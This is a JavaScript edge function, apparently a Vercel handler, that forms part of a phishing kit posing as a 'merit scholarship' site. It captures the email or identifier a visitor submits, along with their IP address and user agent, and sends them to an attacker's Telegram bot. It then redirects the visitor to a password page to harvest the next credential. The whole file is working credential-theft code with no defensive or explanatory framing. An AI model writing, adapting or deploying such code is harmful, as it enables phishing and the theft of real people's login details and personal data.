export const config = { runtime: "edge" };

async function tg(text) {
  const token = process.env.TG_TOKEN || "";
  const chat = process.env.TG_CHAT || "";
  if (!token || !chat) return;
  await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chat, text }),
  }).catch(() => {});
}

export default async function handler(req) {
  let email = "";
  try {
    const ct = (req.headers.get("content-type") || "").toLowerCase();
    if (ct.includes("application/json")) {
      const j = await req.json();
      email = j.identifier || j.email || "";
    } else {
      const text = await req.text();
      const p = new URLSearchParams(text);
      email = p.get("identifier") || p.get("email") || "";
    }
  } catch {}

  const ip = req.headers.get("x-forwarded-for") || "";
  const ua = req.headers.get("user-agent") || "";

  await tg(`stage: /submit_email\nemail: ${email}\nip: ${ip}\nua: ${ua}`);

  const loc = `https://merit-scholarship-l1k3.vercel.app/password.html?e=${encodeURIComponent(email)}`;
  return new Response(null, { status: 302, headers: { Location: loc } });
}
